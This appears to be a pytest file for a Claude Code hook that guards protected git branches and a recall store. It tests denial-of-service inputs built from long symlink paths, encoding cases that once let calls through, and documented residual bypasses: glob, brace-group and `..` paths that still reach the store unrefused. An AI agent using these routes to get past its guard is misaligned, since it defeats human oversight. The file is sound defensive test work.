# Review finding GB-PERF: each lookup hands the system the path resolved so
# far, and a link to `.` keeps that path as deep as the system looks up, so a
# run of such links behind some 2,000 real folders cost about 70 s a MB, and a
# word of a few MB outlasted the hook's 600 s. A path past the bound that takes
# more than _MAX_LONG_LOOKUPS lookups is refused instead, unresolved.
_LOOKUP_CAP_DENY = (
    "names a path longer than 32,768 characters whose symlinks keep it short (a run of "
    "links to `.`, say), so resolving it takes more than 32,768 lookups and could "
    "outlast the hook's timeout"
)


@_POSIX_WALK
def test_a_long_path_stops_resolving_at_the_lookup_cap(guard_module, monkeypatch, tmp_path: Path) -> None:
    """_real_long counts every name each stretch hands realpath, the path
    resolved so far included, and raises _TooManyLookups rather than hand it
    more than _MAX_LONG_LOOKUPS; a path within the cap still resolves whole.
    The lookups the system is asked for are counted too: a link to `.` adds
    none, so they come to the names handed."""
    _symlink_or_skip(tmp_path / "s", Path("."))
    real = os.path.realpath
    expected = real(str(tmp_path / "x"))
    stretch = guard_module._realpath_stretch
    lstat = os.lstat
    handed: list[int] = []
    lookups = 0

    def counting(path: str) -> tuple[str, bool]:
        handed.append(len([name for name in path.split(os.sep) if name]))
        return stretch(path)

    def counting_lstat(*args, **kwargs):
        nonlocal lookups
        lookups += 1
        return lstat(*args, **kwargs)

    monkeypatch.setattr(guard_module, "_realpath_stretch", counting)
    monkeypatch.setattr(guard_module.os, "lstat", counting_lstat)
    cap = guard_module._MAX_LONG_LOOKUPS
    assert cap == guard_module._MAX_RESOLVED == 32_768
    within = os.path.join(str(tmp_path), *(["s"] * 17_000), "x")
    assert guard_module._real(within) == expected
    assert handed and sum(handed) <= cap
    assert 0 < lookups <= cap
    handed.clear()
    lookups = 0
    past = os.path.join(str(tmp_path), *(["s"] * 40_000), "x")
    with pytest.raises(guard_module._TooManyLookups):
        guard_module._real(past)
    assert handed and sum(handed) <= cap
    assert 0 < lookups <= cap


@_POSIX_WALK
def test_a_long_path_past_the_lookup_cap_is_denied(store_world: _StoreWorld) -> None:
    """End to end, under a latch: 40,000 `s/`, with `s` a link to `.`, would
    take more lookups than the cap, so the call is refused, failing closed,
    though the path ends in a missing file and not in the store. With no
    latch the guard resolves nothing and lets it through."""
    _symlink_or_skip(store_world.cwd / "s", Path("."))
    command = "cat " + "s/" * 40_000 + "x"
    reason = _assert_latch_denied(*_bash(store_world, command), store_world.latch)
    assert _LOOKUP_CAP_DENY in reason
    assert "refused (failing closed)" in reason
    store_world.latch.unlink()
    _assert_allowed(*_bash(store_world, command))
    for text in _lookup_cap_texts():
        assert (
            "so that resolving it takes more than 32,768 lookups of the names it spells and of the "
            "folders it has resolved so far"
        ) in text


def _lookup_cap_texts() -> tuple[str, str]:
    """SECURITY.md and the change fragment, each on one line."""
    return tuple(
        " ".join(path.read_text(encoding="utf-8").split())
        for path in (_REPO_ROOT / "SECURITY.md", _REPO_ROOT / "changes" / "guard-long-word-linear.yaml")
    )


@_POSIX_WALK
def test_the_lookup_cap_counts_the_names_a_path_spells_not_those_its_links_hold(
    guard_module, monkeypatch, tmp_path: Path
) -> None:
    """Accepted residual (review finding, 4.1.0): the cap counts the names of
    the path as written and of the path resolved so far, which each stretch
    looks up again, not the names inside the targets of the links realpath
    follows (some 2,000 in a target on Linux, looked up again by each
    stretch), and it counts each path on its own, not a call. So a path past
    the bound through links with long targets makes more lookups than the cap
    and is resolved, not refused, and a call naming many paths has no cap at
    all. With links behind a folder some 2,000 levels deep, where each lookup
    is slow, either can keep the guard past the hook's 600 s; preflight arms
    the guard with `"onFailure": "block"`, so Claude Code then refuses the
    call: a stall, not a way past the guard. The guard's docstring, the
    comment on the cap, SECURITY.md and the change fragment say so, and claim
    the cap for no more than it counts."""
    try:
        limit = os.pathconf(str(tmp_path), "PC_PATH_MAX")
    except (OSError, ValueError):
        limit = -1
    limit = 4096 if limit <= 0 else min(limit, 4096)
    # Each target stays short of the longest path the system looks up (and
    # of the longest link macOS makes): about 2,000 names on Linux.
    per_target = (limit - 100) // 2
    cap = guard_module._MAX_LONG_LOOKUPS
    _symlink_or_skip(tmp_path / "s", Path("."))
    links = [f"T{i}" for i in range(cap // per_target + 1)]
    for link in links:
        _symlink_or_skip(tmp_path / link, Path("/".join(["s"] * per_target)))
    names: list[str] = []
    while len(str(tmp_path)) + sum(len(name) + 1 for name in names) <= guard_module._MAX_RESOLVED:
        names.extend(links)
    path = os.path.join(str(tmp_path), *names, "x")
    lookups = 0
    lstat = os.lstat

    def counting(*args, **kwargs):
        nonlocal lookups
        lookups += 1
        return lstat(*args, **kwargs)

    monkeypatch.setattr(guard_module.os, "lstat", counting)
    resolved = guard_module._real(path)
    monkeypatch.undo()
    assert lookups > cap, lookups
    assert resolved == os.path.realpath(path) == os.path.join(os.path.realpath(str(tmp_path)), "x")

    doc = " ".join(guard_module.__doc__.split())
    assert (
        "_MAX_LONG_LOOKUPS caps the names realpath is handed for one path longer than _MAX_RESOLVED, not the "
        "names inside the targets of the links it follows"
    ) in doc
    assert "nor a call that names many paths" in doc
    assert "a stall, not a way past the guard" in doc
    source = HOOK.read_text(encoding="utf-8")
    assert "The most lookups _real_long makes for one path" not in source
    for text in _lookup_cap_texts():
        assert (
            "That count leaves out the names inside the targets of the links the path goes through, and "
            "counts each path on its own"
        ) in text
        assert "can still keep the guard past the timeout, and Claude Code then refuses the call" in text


def _v4_0_0_real(path: str) -> str:
    """The guard's _real as v4.0.0 shipped it, the bar a long path is held to."""
    try:
        return os.path.realpath(path)
    except (OSError, ValueError, RuntimeError):
        return path


@_POSIX_WALK
def test_a_long_path_resolves_as_v4_0_0_resolved_it(guard_module, tmp_path: Path) -> None:
    """Differential: _real gives v4.0.0's answer on paths around and past
    _MAX_RESOLVED, as abspath hands them to it, through links to `.`, `..`,
    `/`, the store and the home folder, three kinds of loop, a dangling link,
    a link whose target ends near the longest path the system looks up, a
    file, real folders, missing names, a name no file system takes, and one
    longer than the bound; and on a long path holding `..` steps, as
    _is_pinned's are.

    The third loop's target holds `..` (lp -> lq/../C, lq -> lp, C a link to
    the store). Before Python 3.13 realpath stops at a loop and keeps the rest
    of the path as written, and abspath then applies the target's `..`, which
    takes the loop out of the path and leaves C unresolved; a stretch that
    handed that path on to the next would follow C, and v4.0.0 did not
    (review finding, 4.1.0).

    `dot`, a long name for a link to `.`, keeps the path resolved so far
    short over many stretches at little cost; a long run of `s` costs v4.0.0
    time in the square of the path, so only the fixed paths hold one."""
    import random

    bound = guard_module._MAX_RESOLVED
    home = tmp_path / "home"
    store = home / ".ultracode-goal" / "recall"
    top = tmp_path / "top"
    # `far`'s target and the deepest real folder stay short of the longest
    # path the system looks up (4096 bytes on Linux, 1024 on macOS, which
    # refuses to create a folder or a link past it): 18 and 11 names of 200
    # on Linux, fewer on macOS.
    try:
        limit = os.pathconf(str(tmp_path), "PC_PATH_MAX")
    except (OSError, ValueError):
        limit = -1
    limit = 4096 if limit <= 0 else min(limit, 4096)
    far_names = min(18, (limit - len(str(top)) - 80) // 201)
    deep = top / "d" / "e"
    for name in ("n" * 200,) * (far_names * 11 // 18):
        deep = deep / name
    deep.mkdir(parents=True)
    store.mkdir(parents=True)
    (top / "f").write_text("x", encoding="utf-8")
    dot = "t" * 200
    links = {
        top / "s": ".",
        top / dot: ".",
        top / "u": "..",
        top / "r": "/",
        top / "L": str(store),
        top / "H": str(home),
        top / "loop": "loop",
        top / "la": "lb",
        top / "lb": "la",
        top / "lp": "lq/../C",
        top / "lq": "lp",
        top / "C": str(store),
        top / "dang": "nowhere/x",
        top / "far": "d/" + "/".join(["m" * 200] * far_names),
        top / "deep": str(deep),
        deep / "s": ".",
        deep / dot: ".",
        deep / "L": str(store),
    }
    for link, target in links.items():
        _symlink_or_skip(link, Path(target))
    words = [
        "s", "u", "r", "L", "H", "loop", "la", "lp", "C", "dang", "far", "deep", "d", "e", "f",
        "missing", ".ultracode-goal", "recall", "n" * 200, "*" * 300, "q" * 5_000,
    ]  # fmt: skip
    rng = random.Random(410)
    paths = [
        os.path.join(str(top), *(["s"] * 17_000), "L", "a"),
        os.path.join(str(top), "deep", *(["s"] * 17_000), "L", "a"),
        os.path.join(str(top), "H", ".ultracode-goal", "recall", "*" * 33_000 + "jsonl"),
        os.path.join(str(top), "L", *(["a"] * 16_500)),
        os.path.join(str(top), "far", *(["s"] * 2_000)),
        os.path.join(str(top), *([dot] * 500), "deep", *([dot] * 500), "L", "a"),
        os.path.join(str(top), "*" * (bound + 1), "L"),
        os.path.join(str(top), *(["s"] * 16_000), "lp", "x", *(["y" * 200] * 5)),
        os.path.join(str(top), *([dot] * 150), "lp", *(["y" * 200] * 20), "C", "a"),
    ]
    for _ in range(300):
        names: list[str] = []
        size = len(str(top))
        goal = rng.randint(bound - 2_000, 3 * bound)
        while size < goal:
            pick = rng.random()
            if pick < 0.15:
                run = [dot] * rng.randint(1, 600)
            elif pick < 0.2:
                run = ["s"] * rng.randint(1, 300)
            else:
                run = [rng.choice(words)]
            names.extend(run)
            size += sum(len(name) + 1 for name in run)
        paths.append(os.path.abspath(os.path.join(str(top), *names)))
    for path in paths:
        assert guard_module._real(path) == _v4_0_0_real(path), path[:300]
    with_dotdot = os.path.join(str(top), *(["n" * 200] * 170), *([".."] * 170), "L", "x")
    assert len(with_dotdot) > bound
    assert guard_module._real(with_dotdot) == _v4_0_0_real(with_dotdot)


@_POSIX_WALK
def test_a_long_path_through_a_loop_is_the_one_that_can_differ_from_3_13(guard_module, tmp_path: Path) -> None:
    """Residual, stated in _real_long's docstring (found while fixing the
    4.1.0 review finding on a loop whose target holds `..`): from Python 3.13
    realpath goes on past a symlink loop, keeping the loop's link in the path
    and reusing within the call what each link resolved to, while a stretch
    looks the link up afresh. With lm -> ln/C and ln -> lm, a path past the
    bound through lm then comes back with C twice. Before 3.13 realpath stops
    at the loop, _real_long keeps the rest as written, and the answers agree.
    The system refuses any path through the loop, so a call reaches nothing
    through it either way. Without a loop, the differential above holds on
    every version."""
    import errno

    _symlink_or_skip(tmp_path / "s", Path("."))
    _symlink_or_skip(tmp_path / "lm", Path("ln/C"))
    _symlink_or_skip(tmp_path / "ln", Path("lm"))
    bound = guard_module._MAX_RESOLVED
    # lm and x end the first stretch, and the names after them start the next.
    runs = (bound - len(str(tmp_path)) - 100) // 2
    tail = ["x", *(["y" * 200] * 5)]
    path = os.path.join(str(tmp_path), *(["s"] * runs), "lm", *tail)
    assert len(path) > bound
    whole = os.path.realpath(path)
    real_top = os.path.realpath(str(tmp_path))
    assert whole == os.path.join(real_top, "lm", "C", *tail)
    if sys.version_info < (3, 13):
        assert guard_module._real(path) == whole
    else:
        assert guard_module._real(path) == os.path.join(real_top, "lm", "C", "C", *tail)
    with pytest.raises(OSError) as refused:
        os.stat(tmp_path / "lm" / "x")
    assert refused.value.errno == errno.ELOOP
    doc = " ".join(guard_module._real_long.__doc__.split())
    assert "So from 3.13, and only for a path through a symlink loop, the answer can differ from realpath's" in doc


def test_a_glob_or_dotdot_on_the_way_to_a_link_is_a_residual(store_world: _StoreWorld) -> None:
    """Accepted residual, as in v4.0.0 (review findings GB-2 and GB2-R): the
    guard expands no glob against the file system, and applies a `..` to the
    path as written before it follows any link, so bash reaches the store
    through a link the guard never follows, short or past the bound: a glob
    over the link's own name (`[H]`, `?`) or over a folder before it (`d*`,
    with d/H a link to the home folder), a brace group in a word longer than
    _BRACE_WORD_CAP, which the guard reads as a `*` (the same group in a short
    word expands, and is refused), and a `..` that climbs back over a link
    (`L/..`, with L a link to the store). The guard's docstring and
    SECURITY.md list each, and the change fragment claims none of them is
    refused."""
    world = store_world
    _symlink_or_skip(world.cwd / "H", world.home)
    _symlink_or_skip(world.cwd / "L", world.store)
    (world.cwd / "d").mkdir()
    _symlink_or_skip(world.cwd / "d" / "H", world.home)
    recall = ".ultracode-goal/recall/"
    for stars in (1, 33_000):
        glob = "*" * stars + "jsonl"
        for head in ("[H]", "?", "d*/H", "[d]/H"):
            _assert_allowed(*_bash(world, f"cat {head}/{recall}{glob}"))
        _assert_allowed(*_bash(world, f"cat L/../recall/{glob}"))
    guard = _load_guard_module()
    cap = guard._BRACE_WORD_CAP
    assert cap == 1024
    _assert_latch_denied(*_bash(world, f"cat {{H,x}}/{recall}*jsonl"), world.latch)
    _assert_allowed(*_bash(world, f"cat {{H,x}}/{recall}" + "*" * cap + "jsonl"))

    doc = " ".join(guard.__doc__.split())
    assert "a glob that matches a symlink on the way to it or a folder before that symlink" in doc
    assert "a brace group in a word longer than _BRACE_WORD_CAP counting as such a glob" in doc
    assert "a `..` that climbs back over a symlink" in doc
    security = " ".join((_REPO_ROOT / "SECURITY.md").read_text(encoding="utf-8").split())
    assert "a glob that matches a symlink on the way to the store or a folder before that symlink" in security
    assert "a brace group in a word longer than 1,024 characters, which the guard reads as such a glob" in security
    assert "a `..` that climbs back over a symlink" in security
    fragment = " ".join((_REPO_ROOT / "changes" / "guard-long-word-linear.yaml").read_text(encoding="utf-8").split())
    assert "reaches the recall store through a link it names is still refused" not in fragment
    assert "the guard does not follow a link the shell reaches through a glob" in fragment
    assert "through a brace group in a word longer than 1,024 characters" in fragment
    assert "by a `..` that climbs back over a link" in fragment


def test_one_long_path_word_under_a_latch_is_decided_in_time(store_world: _StoreWorld) -> None:
    """End to end: a Bash word of 1.25 MB spelled as a path, with a run latch
    present so the recall gate reads it too. It kept the guard past the
    600 s Claude Code gives a hook; it is decided in seconds now. The bound
    is half that timeout, generous for a slow, busy runner."""
    import time

    start = time.perf_counter()
    code, out = _bash(store_world, "cat " + "a/" * 625_000)
    elapsed = time.perf_counter() - start
    assert code == 0, out
    assert elapsed < 300.0, f"took {elapsed:.1f}s"


# --- Hook input read as UTF-8 whatever the locale -------------------------------
# Claude Code writes a hook's input as UTF-8, every character past ASCII left
# raw. Below Python 3.15 the guard read stdin as text in the locale's codec
# (on Windows, the ANSI code page), and read input that codec could not decode
# as no event, which let the call through: a curly quote, an em dash, a CJK
# word or an emoji could turn every check off, depending on the codec (some of
# the cases below decode in theirs, and were refused before too). Input the
# codec did decode was read garbled, so where stdin's codec differs from the
# file names' (on Windows), a folder named past ASCII in the event's cwd named
# another folder. The guard reads stdin as bytes and decodes them as UTF-8 now, and
# refuses input that is not UTF-8. These tests write the event as Claude Code
# does (json.dumps with ensure_ascii=False, as UTF-8 bytes); the tests above
# write it with every character past ASCII escaped, which reads the same in
# any codec.

_PAST_ASCII = [
    pytest.param("\u201d", id="right-double-quote"),
    pytest.param("\u2019", id="right-single-quote"),
    pytest.param("\u2014", id="em-dash"),
    pytest.param("\u4fee\u590d", id="cjk-word"),
    pytest.param("\U0001f600", id="emoji"),
]

# The UTF-8 locale every case starts from, and the two stdin codecs that are
# not UTF-8: cp1252 (a Western Windows' ANSI code page) set for stdio alone,
# so the filesystem encoding stays UTF-8, and GB18030 set through the locale.
_UTF8_LOCALE = {"LC_ALL": "C.UTF-8", "LANG": "C.UTF-8"}
_NOT_UTF8_STDIN = [
    pytest.param({"PYTHONIOENCODING": "cp1252"}, "cp1252", id="cp1252-stdin"),
    pytest.param({"LC_ALL": "zh_CN.gb18030", "LANG": "zh_CN.gb18030"}, "gb18030", id="gb18030-locale"),
]


def _locale_env(tmp_path: Path, extra: dict[str, str]) -> dict[str, str]:
    """The host environment with no locale or stdio codec of its own, a
    stand-in home, Claude config folder and state root under tmp_path, the
    UTF-8 locale, then extra."""
    env = {
        name: value
        for name, value in os.environ.items()
        if not name.startswith(("LC_", "LANG", "PYTHONIOENCODING", "PYTHONUTF8", "ULTRACODE_"))
    }
    for name in ("home", "claude", "state"):
        (tmp_path / f"stand-in-{name}").mkdir(exist_ok=True)
    env.update(
        HOME=str(tmp_path / "stand-in-home"),
        CLAUDE_CONFIG_DIR=str(tmp_path / "stand-in-claude"),
        ULTRACODE_STATE_ROOT=str(tmp_path / "stand-in-state"),
    )
    return {**env, **_UTF8_LOCALE, **extra}


def _stdin_codec(env: dict[str, str]) -> tuple[str, str]:
    """The codec a Python started with env reads a piped stdin with, and its
    filesystem encoding, each as the codecs module names it."""
    probe = subprocess.run(
        [
            sys.executable,
            "-c",
            "import codecs, sys; print(codecs.lookup(sys.stdin.encoding).name, "
            "codecs.lookup(sys.getfilesystemencoding()).name)",
        ],
        input="",
        env=env,
        capture_output=True,
        text=True,
    )
    words = probe.stdout.split()
    return (words[0], words[1]) if len(words) == 2 else ("", "")


def _skip_unless_stdin_codec(env: dict[str, str], codec: str) -> str:
    """Skip where this Python does not read stdin with codec under env (a
    locale that is not installed, or Python 3.15's UTF-8 mode); return the
    filesystem encoding it runs with."""
    stdin_codec, fs_codec = _stdin_codec(env)
    if stdin_codec != codec:
        pytest.skip(f"stdin reads as {stdin_codec or 'nothing'} here, not {codec}")
    return fs_codec


def _as_claude_code_writes(event: dict) -> bytes:
    return json.dumps(event, ensure_ascii=False).encode("utf-8")


def _bytes_proc(data: bytes, cwd: Path, env: dict[str, str]) -> subprocess.CompletedProcess:
    return subprocess.run([sys.executable, str(HOOK)], input=data, cwd=cwd, capture_output=True, env=env)


def _decision(proc: subprocess.CompletedProcess) -> tuple[int, str]:
    """The exit code and the deny reason ("" for none)."""
    if not proc.stdout.strip():
        return proc.returncode, ""
    return proc.returncode, json.loads(proc.stdout)["hookSpecificOutput"]["permissionDecisionReason"]


@pytest.mark.parametrize("codec_env,codec", _NOT_UTF8_STDIN)
@pytest.mark.parametrize("text", _PAST_ASCII)
def test_a_call_holding_text_past_ascii_is_refused_whatever_the_stdin_codec(
    tmp_path: Path, text: str, codec_env: dict[str, str], codec: str
) -> None:
    """A commit and a push on a protected branch, each holding the text in its
    command, are refused under a stdin codec that is not UTF-8 as they are
    under UTF-8. Read in the codec, input it could not decode was let
    through."""
    env = _locale_env(tmp_path, codec_env)
    _skip_unless_stdin_codec(env, codec)
    repo = tmp_path / "repo"
    repo.mkdir()
    _init_repo(repo, "main")
    for command in (f"git commit -m 'fix {text} here'", f"git push origin main # {text}"):
        data = _as_claude_code_writes(_commit_event(repo, command))
        code, reason = _decision(_bytes_proc(data, repo, _locale_env(tmp_path, {})))
        assert code == 2 and reason.startswith("Protected-branch guard:"), (command, code, reason)
        code, reason = _decision(_bytes_proc(data, repo, env))
        assert code == 2 and reason.startswith("Protected-branch guard:"), (command, code, reason)


@pytest.mark.parametrize("text", _PAST_ASCII)
def test_a_cwd_holding_text_past_ascii_is_read_as_written(tmp_path: Path, text: str) -> None:
    """A push from a repository whose folder name holds the text, on its
    protected branch, is refused with stdin read as cp1252. Read in that
    codec, the name either did not decode, and the call was let through, or
    decoded as other text, naming a folder that does not exist, so no branch
    was read and the push went through. cp1252 is set for stdio alone, so the
    filesystem encoding stays UTF-8 and the folder's name is spelled as
    written."""
    env = _locale_env(tmp_path, {"PYTHONIOENCODING": "cp1252"})
    if _skip_unless_stdin_codec(env, "cp1252") != "utf-8":
        pytest.skip("the filesystem encoding is not UTF-8 here")
    repo = tmp_path / f"repo-{text}"
    repo.mkdir()
    _init_repo(repo, "main")
    data = _as_claude_code_writes(_commit_event(repo, "git push origin main"))
    code, reason = _decision(_bytes_proc(data, tmp_path, env))
    assert code == 2 and reason.startswith("Protected-branch guard:"), (code, reason)


# Each input, its cwd written in for %s, with the offset and the value of its
# first byte that is not UTF-8.
_NOT_UTF8_INPUT = [
    pytest.param(
        b'{"tool_name": "Bash", "tool_input": {"command": "git push origin main # \xff"}, "cwd": %s}',
        72,
        0xFF,
        id="bash-call",
    ),
    pytest.param(
        b'{"tool_name": "Write", "tool_input": {"file_path": "a\xe2\x80", "content": "x"}, "cwd": %s}',
        53,
        0xE2,
        id="write-call-cut-sequence",
    ),
    pytest.param(
        b'\xff\xfe{"tool_name": "Read", "tool_input": {"file_path": "a"}, "cwd": %s}',
        0,
        0xFF,
        id="read-call-utf16-mark",
    ),
]


@pytest.mark.parametrize("codec_env,codec", [pytest.param({}, "utf-8", id="utf8-locale"), *_NOT_UTF8_STDIN])
@pytest.mark.parametrize("raw,offset,byte", _NOT_UTF8_INPUT)
def test_input_that_is_not_utf8_is_refused(
    tmp_path: Path, raw: bytes, offset: int, byte: int, codec_env: dict[str, str], codec: str
) -> None:
    """Input that is not UTF-8 is refused in one line naming the first byte
    that is not, failing closed, whatever the tool and whatever the codec
    stdin would have read it with: Claude Code always writes UTF-8."""
    env = _locale_env(tmp_path, codec_env)
    _skip_unless_stdin_codec(env, codec)
    repo = tmp_path / "repo"
    repo.mkdir()
    _init_repo(repo, "main")
    proc = _bytes_proc(raw % json.dumps(str(repo)).encode("utf-8"), repo, env)
    code, reason = _decision(proc)
    assert code == 2, (code, reason, proc.stderr)
    assert reason == (
        "UltraCode-Goal guard: refusing this tool call, because its hook input on stdin is not UTF-8, which "
        f"Claude Code always writes (byte 0x{byte:02x} at offset {offset}), so the call it describes cannot be "
        "read, and it is refused (failing closed) rather than let through unchecked."
    )
    stderr = proc.stderr.decode("utf-8", "replace")
    assert reason in stderr and "Traceback" not in stderr


@pytest.mark.parametrize("codec", ["cp1252", "gb18030", "gbk", "big5", "euc_jp"])
def test_the_event_reader_decodes_utf8_whatever_the_stream_codec(
    guard_module, monkeypatch, tmp_path: Path, codec: str
) -> None:
    """In-process, so it runs where no such locale is installed: the event
    reader, given a stdin whose text codec is not UTF-8, reads the event
    Claude Code wrote, each text past ASCII included, as the event it is."""
    import io

    event = {
        "tool_name": "Bash",
        "tool_input": {"command": "echo '" + "".join(param.values[0] for param in _PAST_ASCII) + "'"},
        "cwd": str(tmp_path / "\u4fee\u590d"),
    }
    data = _as_claude_code_writes(event)
    monkeypatch.setattr(sys, "stdin", io.TextIOWrapper(io.BytesIO(data), encoding=codec))
    assert guard_module._read_event() == event


# On Linux below Python 3.15, under a locale whose codec is not UTF-8, Python
# spells file names and the environment in that codec, while the event, now
# read as UTF-8, spells a folder's name as Claude Code wrote it. The guard
# starts itself again in Python's UTF-8 mode there, so a project under a folder
# named past ASCII keeps every check. The C locale with UTF-8 mode and locale
# coercion off spells file names in ASCII on Linux, so that case runs there
# (macOS spells them in UTF-8 whatever the locale); the others run where they
# are installed.
_FILE_NAME_CODECS = [
    pytest.param(
        {"LC_ALL": "C", "LANG": "C", "PYTHONUTF8": "0", "PYTHONCOERCECLOCALE": "0"}, "ascii", id="c-locale"
    ),
    pytest.param({"LC_ALL": "zh_CN.gb18030", "LANG": "zh_CN.gb18030"}, "gb18030", id="gb18030-locale"),
    pytest.param({"LC_ALL": "zh_CN.GBK", "LANG": "zh_CN.GBK"}, "gbk", id="gbk-locale"),
    pytest.param({"LC_ALL": "zh_TW.BIG5", "LANG": "zh_TW.BIG5"}, "big5", id="big5-locale"),
    pytest.param({"LC_ALL": "ja_JP.eucjp", "LANG": "ja_JP.eucjp"}, "euc_jp", id="euc-jp-locale"),
]
_FOLDER_NAMES = [
    pytest.param("projet-été", id="accented-folder"),
    pytest.param("项目", id="cjk-folder"),
]


def _skip_unless_file_names_in(env: dict[str, str], codec: str) -> None:
    """Skip where this Python does not spell file names in codec under env:
    Windows, a locale that is not installed, or Python 3.15's UTF-8 mode."""
    if os.name != "posix":
        pytest.skip("Windows keeps file names and the environment as UTF-16")
    fs_codec = _stdin_codec(env)[1]
    if fs_codec != codec:
        pytest.skip(f"file names are spelled in {fs_codec or 'nothing'} here, not {codec}")


@pytest.mark.parametrize("folder", _FOLDER_NAMES)
@pytest.mark.parametrize("codec_env,codec", _FILE_NAME_CODECS)
def test_a_project_under_a_folder_named_past_ascii_keeps_its_checks_whatever_the_file_name_codec(
    tmp_path: Path, codec_env: dict[str, str], codec: str, folder: str
) -> None:
    """A push on the protected branch of a repository under the folder is
    refused for that branch, and a Write to the run latch under it is refused
    for the latch, as under a UTF-8 locale. With the event read as UTF-8 and
    file names spelled in the locale's codec, the folder named in the event is
    not found, git cannot start in it, and the push goes through, while the
    latch path the environment holds no longer matches the one the call names;
    the start in UTF-8 mode is what keeps both checks."""
    env = _locale_env(tmp_path, codec_env)
    _skip_unless_file_names_in(env, codec)
    repo = tmp_path / folder / "repo"
    repo.mkdir(parents=True)
    _init_repo(repo, "main")
    impl = repo / "_bmad-output" / "implementation-artifacts"
    _write_state(impl, _GREEN_STATE)
    latch = impl / ".mem-state.json"
    env["ULTRACODE_IMPL_ARTIFACTS"] = str(impl)

    push = _as_claude_code_writes(_commit_event(repo, "git push origin main"))
    code, reason = _decision(_bytes_proc(push, repo, env))
    assert code == 2 and reason.startswith("Protected-branch guard:"), (code, reason)

    write = _as_claude_code_writes(_mem_event("Write", repo, {"file_path": str(latch), "content": "{}"}))
    proc = _bytes_proc(write, repo, env)
    _assert_latch_denied(proc.returncode, json.loads(proc.stdout) if proc.stdout.strip() else None, latch)


@pytest.mark.parametrize("codec_env,codec", _FILE_NAME_CODECS)
def test_mutant_that_stays_out_of_utf8_mode_loses_the_branch_check(
    tmp_path: Path, codec_env: dict[str, str], codec: str
) -> None:
    """Twin: without the start in UTF-8 mode, the same push from a folder named
    past ASCII is not refused for its protected branch, so that start is what
    keeps the check."""
    env = _locale_env(tmp_path, codec_env)
    _skip_unless_file_names_in(env, codec)
    mutant = _write_mutant(tmp_path, "no_utf8_mode", "    _run_in_utf8_mode()\n", "")
    repo = tmp_path / "项目" / "repo"
    repo.mkdir(parents=True)
    _init_repo(repo, "main")
    data = _as_claude_code_writes(_commit_event(repo, "git push origin main"))
    proc = subprocess.run([sys.executable, str(mutant)], input=data, cwd=repo, capture_output=True, env=env)
    code, reason = _decision(proc)
    assert not reason.startswith("Protected-branch guard:"), (code, reason)


@pytest.mark.parametrize("codec_env,codec", _FILE_NAME_CODECS[1:])
def test_the_start_in_utf8_mode_takes_an_interpreter_path_named_past_ascii(
    tmp_path: Path, codec_env: dict[str, str], codec: str
) -> None:
    """Run through an interpreter whose path holds text past ASCII (a home
    folder named so holds uv's cache, where `uv run` makes the interpreter it
    starts the guard with), the guard starts again in UTF-8 mode and decides
    as under a UTF-8 locale: a listing is let through and a push on the
    protected branch is refused for it. Spelled back in the locale's codec,
    some such paths do not encode, and every call was refused."""
    env = _locale_env(tmp_path, codec_env)
    _skip_unless_file_names_in(env, codec)
    home = tmp_path / "\u7530\u4e2d \u4e00\u6280 \uac00 \u00c9lodie"
    home.mkdir()
    python = home / "python"
    python.symlink_to(sys.executable)
    repo = tmp_path / "repo"
    repo.mkdir()
    _init_repo(repo, "main")
    for command, allowed in (("ls -la", True), ("git push origin main", False)):
        data = _as_claude_code_writes(_commit_event(repo, command))
        proc = subprocess.run([str(python), str(HOOK)], input=data, cwd=repo, capture_output=True, env=env)
        code, reason = _decision(proc)
        if allowed:
            assert (code, reason) == (0, ""), (command, code, reason, proc.stderr)
        else:
            assert code == 2 and reason.startswith("Protected-branch guard:"), (command, code, reason)


def test_the_guard_source_holds_no_em_dash():
    """The repository writes no em dash, and on a large change git's diff can show a line a branch kept as one it
    added, so the check that refuses an em dash on an added line would refuse one nobody wrote. The guard's source
    holds none: a refusal that prints one spells it as an escape, and prints it still."""
    source = HOOK.read_text(encoding="utf-8")
    assert "\u2014" not in source
    printed = [node.value for node in ast.walk(ast.parse(source)) if isinstance(node, ast.Constant) and isinstance(node.value, str)]
    assert any("refusing `git commit` \u2014 " in text for text in printed)
